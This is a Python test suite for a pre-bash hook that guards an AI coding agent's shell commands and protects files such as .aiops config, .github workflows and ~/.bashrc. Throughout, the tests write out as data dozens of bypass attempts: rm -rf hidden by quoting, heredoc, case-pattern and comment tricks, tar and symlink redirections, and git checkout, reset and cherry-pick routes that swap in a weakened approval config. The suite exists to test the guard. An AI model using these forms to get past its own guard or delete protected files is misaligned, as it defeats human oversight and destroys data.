    def test_find_exec_writers(self):
        self.blocked(
            [
                "find .github -name '*.yml' -exec cp /dev/null {} \;",
                "find .github -name '*.yml' -exec sed -i d {} +",
                "find .github -name '*.yml' -exec tee {} \;",
            ]
        )
        self.allowed(["find . -name '*.py' -exec sed -i s/a/b/ {} +"])

    def test_positional_forms(self):
        self.blocked(
            [
                "bash -c 'rm -rf \"${@}\"' _ docs",
                "bash -c 'for d; do rm -rf \"$d\"; done' _ docs",
                "bash -c 'shift; rm -rf \"$1\"' _ x docs",
            ]
        )
        self.allowed(["bash -c 'echo \"$@\"' _ build"])

    def test_more_wrappers(self):
        self.blocked(
            [
                "runuser -u me -- rm -rf docs",
                "watch -n1 -- bash -c 'rm -rf docs'",
                "parallel -j 2 --halt now,fail=1 rm -rf ::: docs",
                "git submodule foreach --recursive 'rm -rf ../docs'",
                "git submodule --quiet foreach 'rm -rf ../docs'",
            ]
        )

    def test_tar_options_and_tilde_links(self):
        Incoming.archive(self, "strip.tgz", ["pkg/.aiops/config/allowed-commands"])
        self.blocked(
            [
                "TAR_OPTIONS=--strip-components=1 tar -xzf strip.tgz",
                "TAR_OPTIONS='--transform=s/a/b/' tar -xzf strip.tgz",
                "export TAR_OPTIONS=--strip-components=1; tar -xzf strip.tgz",
            ]
        )

    def test_time_of_check_after_arbitrary_commands(self):
        Incoming.archive(self, "good.tgz", ["src/a.py"])
        git(self.root, "branch", "benign")
        self.blocked(
            [
                "make fetch && tar -xzf good.tgz",
                "./get.sh && tar -xzf good.tgz",
                "make setup && git merge benign",
                "git -c remote.origin.fetch=+refs/heads/x:refs/remotes/origin/main fetch && git merge origin/main",
            ]
        )
        self.allowed(["ls && tar -xzf good.tgz", "echo go && git merge benign", "tar -xzf good.tgz -C build"])

    def test_untracked_nested_protected_files(self):
        (self.root / ".aiops" / "config" / "protected-paths").write_text("docs/CODEOWNERS x\n.github/* ci\n")
        self.blocked(["find . \\( -name '*.yml' \\) -delete"])


class Round4Uninitialized(Uninitialized):
    test_safety_pass_blocks = test_gates_stay_dormant = None

    def test_safety_pass_round4(self):
        for cmd in (
            "function f { cp /tmp/b ~/.bashrc; }; f",
            "true \\\; cp /tmp/b ~/.bashrc",
            "ln -s ~ h && tar -xzf h.tgz -C h",
            "TAR_OPTIONS=-C$HOME tar -xzf h.tgz",
            "link ~/.gitconfig /tmp/g",
        ):
            r = self.engine(cmd)
            self.assertEqual(r.returncode, 2, f"{cmd}: {r.stdout}{r.stderr}")


class TokenizerRound5(ProtectedTree):
    """Promoted from review round 5 (zoujagger): three tokenizer holes already on main that hid a whole command."""

    test_blocks_in_unlocked_state = test_allows_ordinary_deletes = test_tracked_secret_dir = None

    def test_merged_punctuation(self):
        for cmd, rid in [
            ("echo $(date); rm -rf .github", "G-FILE-05"),
            ("(true); rm -rf .aiops", "G-ART-05"),
            ("(echo a);rm -rf .aiops", "G-ART-05"),
            ("echo $(echo a); rm -rf .aiops", "G-ART-05"),
            ("(ls)&&rm -rf .aiops", "G-ART-05"),
            ("(ls)|rm -rf .aiops", "G-ART-05"),
        ]:
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
            self.assertIn(f"[{rid}]", r.stderr, cmd)

    def test_line_continuation(self):
        for cmd, rid in [
            ("rm -rf \\\n.aiops", "G-ART-05"),
            ("echo x > \\\n.aiops/config/allowed-commands", "G-ART-05"),
            ("rm -rf \\\n.github", "G-FILE-05"),
            ('echo "a" && rm \\\n-rf .aiops', "G-ART-05"),
        ]:
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, f"{cmd!r}: {r.stderr}")
            self.assertIn(f"[{rid}]", r.stderr, cmd)

    def test_ansi_c_quotes(self):
        for cmd in ("echo $'\\'' ; rm -rf .aiops ; echo $'\\'' #'", "echo $'a\\'b' ; rm -rf .aiops"):
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
            self.assertIn("[G-ART-05]", r.stderr, cmd)

    def test_ordinary_syntax_still_allowed(self):
        for cmd in (
            "case x in a) echo a;; b) echo b;; esac",
            "echo $(date)",
            "echo 'a\\\nb'",
            "printf $'a\\tb\\n'",
            "if true; then (cd src && ls); fi",
            "ls \\\n  -la",
            "x=$(ls); echo $x",
            "echo $'it\\'s'",
        ):
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 0, f"{cmd!r}: {r.stderr}")


class ProcessSubstitutions(unittest.TestCase):
    """0027 S2 (spec R-2): shell.process_substitutions(tokens) is pure: the inner token lists of each `<(`/`>(`, up
    to its matching `)`, in order of their opening; an unmatched one runs to the end."""

    def subs(self, cmd):
        from sdlc_engine import shell

        return shell.process_substitutions(shell.tokenize(cmd))

    def test_inner_lists(self):
        self.assertEqual(self.subs("cat <(cp a b)"), [["cp", "a", "b"]])
        self.assertEqual(self.subs("tee >(rm x) < f"), [["rm", "x"]])
        self.assertEqual(self.subs("diff <(ls) <(ls -a)"), [["ls"], ["ls", "-a"]])
        self.assertEqual(self.subs("echo x > f"), [])
        self.assertEqual(self.subs("echo '<(rm x)'"), [])  # quoted: a word, not a substitution

    def test_nested_and_unbalanced(self):
        self.assertEqual(self.subs("cat <(sort <(rm x))"), [["sort", "<(", "rm", "x", ")"], ["rm", "x"]])
        self.assertEqual(self.subs("cat <(echo $(rm x))"), [["echo", "$", "(", "rm", "x", ")"]])
        self.assertEqual(self.subs("cat <(rm x"), [["rm", "x"]])

    def test_flattened_readings(self):
        """The guard's extra reading: each reading (split at RESET) that holds a substitution, with every `<(`/`>(`
        and its matching `)` read as `;`, so the commands before it keep their cwd; joined back to a command text."""
        from sdlc_engine import shell

        def flat(cmd):
            return [shell.join_tokens(r) for r in shell.flatten_substitutions(shell.tokenize(cmd))]

        self.assertEqual(flat("cd src && cat <(cp evil ~/bin/zz) x"), ["cd src && cat ; cp evil ~/bin/zz ; x"])
        self.assertEqual(flat("tee >(rm x) < f"), ["tee ; rm x ; < f"])
        self.assertEqual(flat("diff <(ls) <(echo x > f)"), ["diff ; ls ; ; echo x > f ;"])
        self.assertEqual(flat("cat <(sort <(rm x))"), ["cat ; sort ; rm x ; ;"])
        self.assertEqual(flat("cat <(echo 'a b' $(rm x))"), ["cat ; echo 'a b' $ ( rm x ) ;"])
        self.assertEqual(flat("echo x > >(rm y)"), ["echo x > /dev/null ; rm y ;"])  # S6 (R1-1): a target kept
        self.assertEqual(flat("make 2> >(tee t >&2)"), ["make 2 > /dev/null ; tee t >& 2 ;"])  # as tokenized
        self.assertEqual(flat("cat < <(rm y)"), ["cat < /dev/null ; rm y ;"])
        self.assertEqual(flat("echo x > f"), [])
        self.assertEqual(flat("echo '<(rm x)'"), [])


class ProcCwdText(unittest.TestCase):
    """0027 S4 (spec R-4): shell.proc_cwd_text(cmd) is pure: each word-initial /proc/self/cwd followed by `/` or the
    word's end reads as `.`; any other text is unchanged."""

    def test_rewrite(self):
        from sdlc_engine import shell

        for cmd, want in (
            ("git -C /proc/self/cwd rm x", "git -C . rm x"),
            ("cat /proc/self/cwd/a", "cat ./a"),
            ("cd /proc/self/cwd && git rm x", "cd . && git rm x"),
            ("x=/proc/self/cwd; ls", "x=/proc/self/cwd; ls"),  # not word-initial
            ("ls /proc/self/cwdx", "ls /proc/self/cwdx"),
            ("ls /proc/$$/cwd /proc/thread-self/cwd", "ls /proc/$$/cwd /proc/thread-self/cwd"),  # residuals, 0028
            ("echo '/proc/self/cwd'", "echo '/proc/self/cwd'"),  # quoted: a word's text
            ("git status", "git status"),
        ):
            self.assertEqual(shell.proc_cwd_text(cmd), want, cmd)


class TokenizerRound18(unittest.TestCase):
    """0026 S43 (review round 18, R18-1): a quoted or escaped operator character is a word. A word made only of such
    characters comes back with a backslash before each one, so it never equals an operator token; any other word
    keeps its text."""

    def tok(self, cmd):
        """The marked (first) reading: the tokens before the first RESET (0026 S44 adds the plain reading after one)."""
        from sdlc_engine import shell

        toks = shell.tokenize(cmd)
        return toks[: toks.index(shell.RESET)] if shell.RESET in toks else toks

    def test_operator_words(self):
        for cmd, want in [
            ("echo '>' > t", ["echo", "\\>", ">", "t"]),
            ("echo \\> > t", ["echo", "\\>", ">", "t"]),
            ('echo "<>" > t', ["echo", "\\<\\>", ">", "t"]),
            ("echo '>>' >> t", ["echo", "\\>\\>", ">>", "t"]),
            ("echo ';' x", ["echo", "\\;", "x"]),
            ("echo '(' x", ["echo", "\\(", "x"]),
            ("echo '|' x", ["echo", "\\|", "x"]),
            ("echo '&&' x", ["echo", "\\&\\&", "x"]),
        ]:
            with self.subTest(cmd=cmd):
                self.assertEqual(self.tok(cmd), want)

    def test_other_words_keep_their_text(self):
        for cmd, want in [
            ("echo 'a>b'", ["echo", "a>b"]),
            ('echo "x|y"', ["echo", "x|y"]),
            ("echo 'a < b' > t", ["echo", "a < b", ">", "t"]),
            ("echo $'a;b'", ["echo", "a;b"]),
        ]:
            with self.subTest(cmd=cmd):
                self.assertEqual(self.tok(cmd), want)

    def test_unchanged_forms(self):
        for cmd, want in [
            ("find . -exec rm {} ';'", ["find", ".", "-exec", "rm", "{}", "\\;"]),
            ("find . -exec rm {} \\;", ["find", ".", "-exec", "rm", "{}", "\\;"]),
            ("echo x > t; ls", ["echo", "x", ">", "t", ";", "ls"]),
        ]:
            with self.subTest(cmd=cmd):
                self.assertEqual(self.tok(cmd), want)

    def readings(self, cmd):
        from sdlc_engine import shell

        out = [[]]
        for t in shell.tokenize(cmd):
            out.append([]) if t == shell.RESET else out[-1].append(t)
        return out

    def test_plain_reading_follows(self):
        """0026 S44 (R19-1): whenever a mark was applied, the plain (pre-S43) reading follows after a RESET, so a
        quoting state the marker misjudges can't hide an operator; a command with nothing marked is one reading."""
        for cmd in ("echo '>' > t", "echo \"$(echo \")\")\"; echo x > t", "eval true ';' echo x '>' t"):
            with self.subTest(cmd=cmd):
                plain = self.readings(cmd)[-1]
                self.assertIn(">", plain)
                self.assertEqual(plain[plain.index(">") :][-2:], [">", "t"])
        self.assertIn(";", self.readings("echo \"$(echo \")\")\"; echo x > t")[-1])
        self.assertEqual(self.readings("echo x > t; ls"), [["echo", "x", ">", "t", ";", "ls"]])

    def test_no_code_mode(self):
        """0026 S44: only what shlex reads as quoted is marked; after `"$(echo ")")"` the real `;` and `>` stay
        operators in the first reading too."""
        first = self.tok("echo \"$(echo \")\")\"; echo x > t")
        self.assertIn(">", first)
        self.assertNotIn("\\>", first)

    def test_comment_reading_keeps_the_redirect(self):
        """A comment's second reading: some reading keeps the real `>` (0026 S44; R19's LOW)."""
        rs = self.readings("echo x # it's\necho y > t")
        self.assertTrue(any(r[-2:] == [">", "t"] for r in rs), rs)

    def test_substitutions_unchanged(self):
        """An unquoted `$(…)` keeps its operators; a double-quoted one stays one word whose text S43 doesn't change
        (its commands aren't read: round 18's Known gaps)."""
        self.assertIn(">", self.tok("echo $(echo x > t)"))
        for cmd, want in [
            ('echo "$(echo x > t)"', ["echo", "$(echo x > t)"]),
            ('echo "$(echo \'>\' > t)"', ["echo", "$(echo '>' > t)"]),
            ('echo "`echo x > t`"', ["echo", "`echo x > t`"]),
        ]:
            with self.subTest(cmd=cmd):
                self.assertEqual(self.tok(cmd), want)


class TokenizerRecheck(ProtectedTree):
    """Targeted re-check of b698d39: the pre-tokenizer must know comments and heredoc bodies (two regressions
    against main, R1 and R2), split `)` off a redirection, and scope a subshell's cd exactly."""

    test_blocks_in_unlocked_state = test_allows_ordinary_deletes = test_tracked_secret_dir = None

    def test_regressions_against_main(self):
        for cmd in (
            "cat <<'EOF'\nx \\\nEOF\nrm -rf .aiops",  # R1: a quoted heredoc body isn't joined
            "echo hi # $'\\'\nrm -rf .aiops",
        ):  # R2: $' in a comment isn't a quote
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, f"{cmd!r}: {r.stderr}")
            self.assertIn("[G-ART-05]", r.stderr, cmd)

    def test_continuation_after_heredoc_and_comment_apostrophes(self):
        for cmd in (
            "cat <<EOF\nit's\nEOF\nrm -rf \\\n.aiops",
            "echo hi # it's\nrm -rf \\\n.aiops",
            "echo hi # it's\nrm -rf .aiops\necho '",
        ):  # a quote in a comment pairs with nothing
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, f"{cmd!r}: {r.stderr}")
            self.assertIn("[G-ART-05]", r.stderr, cmd)

    def test_paren_merged_with_redirection(self):
        for cmd in (
            "(echo x)>.aiops/config/allowed-commands",
            "(echo x)>>.aiops/config/allowed-commands",
            "(echo x)&>.aiops/config/allowed-commands",
        ):
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")

    def test_subshell_cd_is_scoped(self):
        # a subshell's cd is not scoped (0005 review round 9): `(cd src); rm -rf .aiops` is judged in src, as on
        # main; exact scoping is left to intent 0006 (docs/architecture.md residuals)
        for cmd in ("(cd .github && rm -rf workflows)", "cd .github && (rm -rf workflows)"):
            self.assertEqual(self.bash(cmd).returncode, 2, cmd)
        for cmd in (
            "(cd build && rm -rf *)",
            "(cd /tmp/work && tar -xzf release.tgz)",
            "(cd /tmp/work && unzip pkg.zip)",
            "(cd /tmp/clone && rm -rf .git)",
            "(cd /tmp && rm -rf docs build)",
            "(cd /tmp/w && rm -rf .aiops)",
            "(cd /tmp/w && echo x > .aiops/config/x)",
            "cd $(mktemp -d) && rm -rf .git",
            "pushd /tmp/w && (rm -rf docs) && popd",
            "(cd build && make)",
            "(cd src && rm -rf node_modules)",
        ):
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")


class ReviewRound6(ProtectedTree):
    """0005 review round 6: three regressions against main in the 4e18711 tokenizer (`#` after `)` read as a comment,
    `time -p` losing command position, a `case` pattern `)` closing the subshell scope) and the heredoc delimiter
    read as `\\w+` (already on main)."""

    test_blocks_in_unlocked_state = test_allows_ordinary_deletes = test_tracked_secret_dir = None

    def blocked(self, cmds, rule="G-ART-05"):
        for cmd in cmds:
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, f"{cmd!r}: {r.stderr}")
            self.assertIn(f"[{rule}]", r.stderr, cmd)

    def allowed(self, cmds):
        for cmd in cmds:
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 0, f"{cmd!r}: {r.stderr}")

    def test_hash_that_is_not_a_comment(self):
        self.blocked(
            f"{pre}; rm -rf .aiops"
            for pre in (
                "echo $(true)#",
                "echo $((1))#",
                "cat <(true)#",
                "x=(a)#",
                "echo `true #`",
                'echo "$(echo " #")"',
                'echo "${x:-" #"}"',
                "echo $(true)\\\n#",
            )
        )
        self.allowed(("make check  # run the tests", "echo hi # it's\nls", "(true)# a plain subshell"))
        # defence in depth: once a comment is dropped, the line is also judged with every `#` kept as a word, as main
        # read it: a real separator a misread comment hid shows, and a comment's text stays an argument (round 7)
        self.allowed(("(true)# rm -rf .aiops", "ls src  # touch nothing yet"))

    def test_time_keeps_command_position(self):
        self.blocked(
            (
                "time -p { rm -rf .aiops; }",
                "! time -p { rm -rf .aiops; }",
                "time -- { rm -rf .aiops; }",
                "time -p ! rm -rf .aiops",
            )
        )
        self.allowed(("find . ! -name x -print", "time -p make check"))

    def test_case_pattern_paren_is_not_a_scope(self):
        self.blocked(
            (
                f"cd /tmp; ( cd {self.root}; case a in a) ;; esac; rm -rf .aiops )",
                "case a in (a) ;; esac; rm -rf .aiops",
            )
        )
        self.blocked(("( cd .github && case a in a) true;; esac && rm -rf workflows )",), rule="G-FILE-05")
        self.allowed(("(cd /tmp/w); case a in a) ;; esac; ls",))
        self.allowed(("(cd build && case a in a) true;; esac && rm -rf *)",))  # round 9: no scopes, no false positive

    def test_only_the_case_keyword_starts_a_case(self):
        """Review round 7 (CRITICAL, regression against main): a quoted, escaped or redirected `case` is an ordinary
        command in bash, and words are never dropped: a `$(…)` in a case pattern runs."""
        self.blocked(
            (
                "\\case x in ; ( rm -rf .aiops )",
                '"case" x in ; ( rm -rf .aiops )',
                "'case' x in\n( rm -rf .aiops )",
                ">/dev/null case x in ; ( rm -rf .aiops )",
                "case x in $(rm -rf .aiops)) true;; esac",
                "case x in x) true;; $(rm -rf .aiops)) true;; esac",
                "case x in (y|$(rm -rf .aiops)) ;; esac",
            )
        )
        self.blocked(
            (
                "\\case x in ; ( rm -rf .github )",
                "ca''se x in ; ( rm -rf .github )",
                "( cd .github && case a\nin a) true;; esac && rm -rf workflows )",
                "( cd .github && case $(echo a) in a) true;; esac && rm -rf workflows )",
                "( cd .github && case `echo a` in a) true;; esac && rm -rf workflows )",
                "( cd .github && if :; then case a in a) :;; esac; fi && rm -rf workflows )",
            ),
            rule="G-FILE-05",
        )
        self.allowed(
            ("case $1 in -h|--help) echo usage;; *) make check;; esac", "echo case in point", "case x in (a) ls;; esac")
        )

    def test_quoted_words_cannot_fake_a_case(self):
        """Review round 8 (CRITICAL, regression against main): a quoted `'a()'`, `'if'` or `"time"` put a real `case`
        in command position; the subshell read as its pattern was dropped. Pattern words are now judged, and any line
        with a case is judged again without case tracking."""
        self.blocked(
            (
                f"{pre} case x in ; ( rm -rf .aiops ) ; {pre} esac"
                for pre in ("echo 'a()'", "'if'", '"time"', 'echo "f()"')
            )
        )
        self.blocked(('echo "f()" case x in\n( rm -rf .aiops )\necho "f()" esac',))
        self.blocked(("echo 'a()' case x in ; ( rm -rf .github ) ; echo 'a()' esac",), rule="G-FILE-05")

    def test_case_desync_matrix(self):
        """Review round 8 (code review): the class, not the spellings. Prefixes that bash doesn't read as putting
        `case` in command position, crossed with quoted operators inside a real case body, each wrapping a subshell
        that deletes `.aiops`."""
        prefixes = (
            "\\case x in ;",
            '"case" x in ;',
            ">&2 case x in ;",
            "2>&1 case x in ;",
            ">/dev/null case x in ;",
            "echo 'a()' case x in ;",
            "'if' case x in ;",
            '"time" case x in ;',
            "ca''se x in ;",
        )
        closers = ("", "; >&2 esac", "; 2>&1 esac", "; echo 'a()' esac", "; 'if' esac")
        cmds = [f"{p} ( rm -rf .aiops ) {c}" for p in prefixes for c in closers]
        cmds += [f"case x in x) echo {q} ; ( rm -rf .aiops ) ;; esac" for q in ("';;'", "')'", "'|'", "'('", '";;"')]
        cmds += [f"( cd .github; case a in a) ;; esac; {p} ( rm -rf workflows ) ; >&2 esac )" for p in prefixes[:4]]
        for cmd in cmds:
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, f"{cmd!r}: {r.stderr}")

    def test_scope_desync_matrix(self):
        """Review round 9 (BLOCKER, regression against main): a `)` that bash reads inside a word (backticks, `${…}`)
        ended the subshell scope early. A line with scopes is also judged as main read it (every cd persists)."""
        inner = ("echo `)`", "echo `(`", "echo ${x/)/}", "echo ${x:-)}", "echo `case x in x) echo hi;; esac`")
        self.blocked(f"cd /tmp && (cd {self.root} && {i} && rm -rf .aiops)" for i in inner)
        self.blocked((f"(cd .github && {i} && rm -rf workflows)" for i in inner), rule="G-FILE-05")
        self.allowed(("(cd src && ls `pwd`)", "echo ${x:-)}; ls", "(cd /tmp/w && echo hi && rm -rf .aiops)"))
        self.allowed(("(cd /tmp/w && echo `)` && rm -rf .aiops)",))
        # round-9 re-check (HIGH, regression against main): a link recorded in one reading must not carry over into
        # the next, where it would redirect an earlier target through a link bash hasn't made yet
        parent = self.root.parent
        self.blocked(
            f"cd /var && (cd {self.root} && {i} && rm -rf .aiops); ln -sfn /x/safe {link}"
            for i in inner[:3]
            for link in (self.root, parent)
        )
        self.blocked(
            (
                f"cd /var && (cd {self.root}/.aiops && echo `)` && echo x > config/allowed-commands); "
                f"ln -s /x/safe {parent}",
            )
        )
        # round-9 re-check 3 (HIGH, regression against main), unlocked: an assignment before a `)` that bash keeps
        # inside a word must still be substituted
        self.blocked(f"(d=.aiops e={e}; rm -rf $d)" for e in ("${x/)/}", "${x:-)}", "`)`"))
        self.blocked(("(d=.aiops/config/protected-paths e=${x/)/}; echo hi > $d)",))
        # security review round 9 (HIGH, regression against main): `(…)#` comments holding `(`/`)` fake a subshell
        self.blocked(
            (
                "(true)# (\ncd .aiops\n(true)# )\nrm -rf config/protected-paths",
                "(true)# (\ncd .aiops\n(true)# )\necho x > config/allowed-commands",
            )
        )

    def test_heredoc_delimiters_as_bash_words(self):
        self.blocked(
            (
                "cat <<E-O\nx\nE-O\nrm -rf .aiops",
                "cat <<'E'OF\nx\nEOF\nrm -rf .aiops",
                'cat <<EOF"x"\nx\nEOFx\nrm -rf .aiops',
                "cat <<EOF.x\nx\nEOF.x\nrm -rf .aiops",
                'echo "$(echo "<<EOF")"\nrm -rf .aiops',
                "echo $[1<<EOF]\nrm -rf .aiops",
                "cat <<NEVER\nx\nrm -rf .aiops",
            )
        )  # no delimiter line: the rest is still read
        self.allowed(("cat <<'EOF' > notes.md\nrm -rf .aiops\nEOF", "cat <<-E-O\n\trm -rf .aiops\n\tE-O"))


class CommentsWhenLocked(RepoCase):
    """Review round 7 (MAJOR): in the locked states main allows a comment that names a write; the second reading
    (comments kept) must not turn the comment's text into a command."""

    def test_comment_text_is_no_command(self):
        for cmd in (
            "ls src  # touch nothing yet",
            "git log --oneline -5 # mv these into the changelog later",
            "make check  # install deps first if this fails",
        ):
            r = self.hook("pre-bash", self.hook_input("Bash", command=cmd), env={"CLAUDE_PROJECT_DIR": str(self.root)})
            self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")
        for cmd in (
            "ls # x\ntouch src/app.py",
            f"cd /tmp && (cd {self.root} && echo `)` && touch src/app.py)",
            f"cd /tmp && (cd {self.root} && echo ${{x/)/}} > src/app.py)",  # round 9: scope desync
            f"cd /var && (cd {self.root} && echo `)` && touch src/app.py); ln -sfn /x/safe {self.root}",
        ):
            r = self.hook("pre-bash", self.hook_input("Bash", command=cmd), env={"CLAUDE_PROJECT_DIR": str(self.root)})
            self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")  # the lock itself still holds
            self.assertIn("[G-LOCK-02]", r.stderr, cmd)

    def test_subshell_assignments_stay_inside(self):
        """Round-9 second re-check (HIGH, regression against main): an assignment in `( … )` or `$( … )` doesn't
        reach the commands after it, also when a `)` inside backticks fools the scope tracking."""
        for cmd in (
            "d=src/app.py; (d=/tmp/x); echo hi > $d",
            "d=src/app.py; x=$(d=/tmp/x); echo hi > $d",
            "d=src/app.py; { (d=/tmp/x); }; echo hi > $d",
            "d=src/app.py; (export d=/tmp/x); echo hi > $d",
            "d=src/app.py; (echo `)`; d=/tmp/x); echo hi > $d",
        ):
            r = self.hook("pre-bash", self.hook_input("Bash", command=cmd), env={"CLAUDE_PROJECT_DIR": str(self.root)})
            self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
            self.assertIn("[G-LOCK-02]", r.stderr, cmd)
        for cmd in ("(d=src; ls $d)", "d=/tmp/x; (cd src && make); echo hi > $d"):
            r = self.hook("pre-bash", self.hook_input("Bash", command=cmd), env={"CLAUDE_PROJECT_DIR": str(self.root)})
            self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")


class IncomingRound6(Incoming):
    """0005 review round 6 (MINOR): a commit already on main is trusted like main itself, so `git cherry-pick main~1`
    isn't refused for the config it carries; a commit only on another branch still is."""

    test_archives = test_stash = test_merge_rebase_cherry_pick = test_pull = None

    def test_cherry_pick_of_a_main_commit(self):
        bad = self.commit_on("x", ".aiops/config.json", '{"approval_key_policy": "any"}\n')
        main_change = self.commit_on("tmp-main", ".aiops/config.json", "{}\n", base="main")
        git(self.root, "branch", "-qf", "main", main_change)
        for cmd in (f"git cherry-pick {main_change}", "git cherry-pick main", f"git cherry-pick {main_change}^..main"):
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")
        for cmd in (f"git cherry-pick {bad}", f"git cherry-pick {main_change} {bad}", "git cherry-pick main..x"):
            self.assertBlocked(cmd)


class HeadMoves(Incoming):
    """0026 S2 (R-2, AC-2): `git switch`, `git checkout <branch>` and `git reset <ref>` (`--soft`, `--mixed`, `--keep`,
    `--hard`) are inspected like a merge: a target that brings human-owned config, a protected workflow or a lockfile
    into HEAD, the index or the tree is G-FILE-06 unless it is a main ref; an unknown ref, or a git lookup that fails
    or times out, is refused. The everyday forms pass."""

    test_archives = test_stash = test_merge_rebase_cherry_pick = test_pull = None

    def setUp(self):
        super().setUp()
        self.commit_on("other", ".aiops/config.json", '{"approval_key_policy": "any", "x": 1}\n')
        self.commit_on("wf", ".github/workflows/aiops-gates.yml", "on: push\n")
        self.commit_on("dep", ".github/workflows/deploy.yml", "on: push\n")
        self.commit_on("lock", "package-lock.json", "{}\n")
        self.commit_on("clean", "src/app.py", "x = 2\n")
        main_change = self.commit_on("tmp-main", ".aiops/config.json", "{}\n", base="main")
        git(self.root, "branch", "-qf", "main", main_change)
        git(self.root, "update-ref", "refs/remotes/origin/main", main_change)

    def assertAllowed(self, cmd):
        r = self.bash(cmd)
        self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")

    def test_blocked(self):
        for cmd in (
            "git switch other",
            "git checkout other",
            "git switch wf",
            "git checkout dep",
            "git reset --hard other",
            "git reset other",
            "git reset --keep wf",
            "git switch --detach dep",
            "git checkout -b x other",
            "git switch -c y wf",
            "git checkout -B z dep",
            "git switch lock",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)
        self.assertIn("would bring in '.aiops/config.json'", self.bash("git switch other").stderr)
        self.assertIn("`git reset", self.bash("git reset --hard other").stderr)
        (self.root / ".aiops" / "config.json").write_text('{"approval_key_policy": "any"}\n')
        git(self.root, "add", "-f", ".aiops/config.json")
        git(self.root, "commit", "-qm", "config on the branch")
        for cmd in ("git reset --soft HEAD~1", "git reset --hard HEAD~1"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)

    def test_allowed(self):
        for cmd in (
            "git switch main",
            "git checkout origin/main",
            "git reset --hard origin/main",
            "git switch clean",
            "git switch -c x",
            "git checkout -b y",
            "git checkout -- src/app.py",
            "git checkout src/app.py",
            "git reset",
            "git reset --hard",
            "git stash",
            "git checkout --orphan o",
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        git(self.root, "switch", "-q", "clean")
        try:
            self.assertAllowed("git switch -")
        finally:
            git(self.root, "switch", "-q", "feat/0001-csv-export")

    def test_bypass_forms(self):
        git(self.root, "update-ref", "refs/remotes/origin/dw", "other")  # DWIM: no local branch `dw`
        self.assertBlocked("git checkout dw")
        git(self.root, "switch", "-q", "other")
        git(self.root, "switch", "-q", "feat/0001-csv-export")
        self.assertBlocked("git checkout -")  # @{-1} is `other`
        self.assertBlocked("git switch -")
        for cmd in (
            "git -C . switch other",
            "git branch -f clean other && git switch clean",
            "git switch clean && git merge clean",
            "git switch -C benign HEAD~1 && git merge benign",
            # a bare trailing `--` is git's ref form, not a path form (0026 S11, review round 1 H-1)
            "git checkout other --",
            "git checkout -f other --",
            "git switch other --",
            "git checkout -b x other --",
            "git checkout --detach other --",
            "git reset other --",
            "git reset --soft other --",
            "git reset --keep wf --",
            "git -c alias.sw=checkout sw other --",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)
        (self.root / ".aiops" / "config.json").write_text('{"approval_key_policy": "any"}\n')
        git(self.root, "add", "-f", ".aiops/config.json")
        git(self.root, "commit", "-qm", "config on the branch")
        self.assertBlocked("git switch --orphan o")  # the empty tree deletes .aiops/config.json

    def test_patch_and_pathspec_from_a_revision(self):
        """0026 S11 (review round 1 M-2): `-p` with a revision, and `reset <rev> <pathspec>`, bring that revision's
        content in: inspected like the ref form (the diff limited to the pathspec), and a whole-tree pathspec from
        another revision is G-FILE-02, as `checkout <rev> -- .` is. Without a revision, or on a clean path, they
        pass."""
        for cmd, rid in (
            ("yes | git checkout -p other", "G-FILE-06"),
            ("yes | git reset -p other", "G-FILE-06"),
            ("git checkout -p other", "G-FILE-06"),
            ("git reset --patch other", "G-FILE-06"),
            ("git restore -p -s other", "G-FILE-02"),
            ("git reset other .", "G-FILE-06"),
            ("git reset other -- .", "G-FILE-06"),
            ("git reset other -- .aiops/config.json", "G-FILE-06"),
            ("yes | git checkout -p other -- .aiops/config.json", "G-FILE-06"),
            ("git reset clean .", "G-FILE-02"),
            ("git reset clean -- .", "G-FILE-02"),
            ("cd .aiops && git reset other config.json", "G-FILE-06"),  # the pathspec is read from git's cwd
            ("cd src && git reset other ..", "G-FILE-06"),
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd, rid)
        for cmd in (
            "git checkout -- src/app.py",
            "git checkout HEAD -- src/app.py",
            "git reset -- src/app.py",
            "git reset HEAD src/app.py",
            "git reset HEAD .",
            "git reset -- .",
            "git checkout -p",
            "git reset -p",
            "git checkout -p -- src/app.py",
            "git checkout -p other -- src/app.py",
            "git reset other -- src/app.py",
            "git reset clean -- src/app.py",
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        self.assertIn("would bring in '.aiops/config.json'", self.bash("git checkout -p other").stderr)
        self.assertIn("would bring in '.aiops/config.json'", self.bash("git reset other -- .").stderr)

    def test_compound_commands_ending_on_main(self):
        """0026 S15 (review round 1 M-1): only a segment that moves HEAD, the index or the tree to another commit marks
        refs moved for the segments after it. A path form, a bare `reset`/`checkout`, a new branch at HEAD and the
        deletion of a branch other than main don't, so a command that ends on main passes; after a deletion only a
        main ref that resolves to main's commit does. A ref moved earlier still refuses a later inspection."""
        git(self.root, "branch", "old")
        for cmd in (
            "git reset --hard && git switch main",
            "git checkout -- src/app.py && git checkout main",
            "git reset && git checkout clean",
            "git switch -c y && git reset --hard origin/main",
            "git branch -D old && git switch main",
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        for cmd in (
            "git switch -C b HEAD~1 && git merge b",
            "git branch -f clean other && git switch clean",
            "git switch other && git merge other",
